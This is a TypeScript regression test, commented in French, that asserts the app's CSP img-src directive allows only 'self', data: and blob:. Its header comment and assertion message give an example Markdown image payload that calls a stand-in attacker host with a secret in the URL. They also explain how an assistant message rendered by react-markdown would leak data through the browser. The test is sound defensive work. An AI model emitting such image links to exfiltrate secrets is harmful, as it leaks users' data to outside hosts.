// Régression : exfiltration de données par image Markdown.
//
// La CSP autorisait `img-src 'self' data: blob: https:`. Un message assistant
// contenant `![](https://attaquant/?data=<secret>)` est rendu en <img> réel par
// ChatThread.tsx (react-markdown, aucun override du composant `img`, aucune
// sanitization), et le navigateur émet la requête : le secret part dans l'URL.
// `connect-src` était déjà bridé — c'était l'image qui restait ouverte.
//
// Le test isole la SEULE directive img-src : comparer la chaîne CSP entière
// casserait au prochain rebuild d'index.html, le hash sha256 de script-src
// devant alors être recalculé (cf. le commentaire au-dessus de l'en-tête).

import { strict as assert } from "node:assert";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, before, describe, it } from "node:test";

const TMP = mkdtempSync(join(tmpdir(), "boby-csp-img-"));
process.env.BOBY_DB_PATH = join(TMP, "test.sqlite");
process.env.BOBY_KEYCHAIN_FILE = join(TMP, "secrets.json");
process.env.NODE_ENV = "test";

const mod = await import("./app.ts");
let app: Awaited<ReturnType<typeof mod.buildApp>>["app"];

before(async () => {
  const built = await mod.buildApp({ port: 0 });
  app = built.app;
  await app.ready();
});

after(async () => {
  await app.close();
  rmSync(TMP, { recursive: true, force: true });
});

describe("CSP — img-src reste local", () => {
  it("n'autorise aucun hôte https arbitraire", async () => {
    // /api/health est public : le hook onSend pose l'en-tête sur toute réponse.
    const res = await app.inject({ method: "GET", url: "/api/health" });
    const csp = res.headers["content-security-policy"];
    assert.equal(typeof csp, "string", "en-tête CSP absent");
    const imgSrc = String(csp)
      .split(";")
      .map((d) => d.trim())
      .find((d) => d.startsWith("img-src"));
    assert.equal(
      imgSrc,
      "img-src 'self' data: blob:",
      "avec 'https:', ![](https://attaquant/?x=secret) exfiltre depuis le rendu Markdown",
    );
  });
});
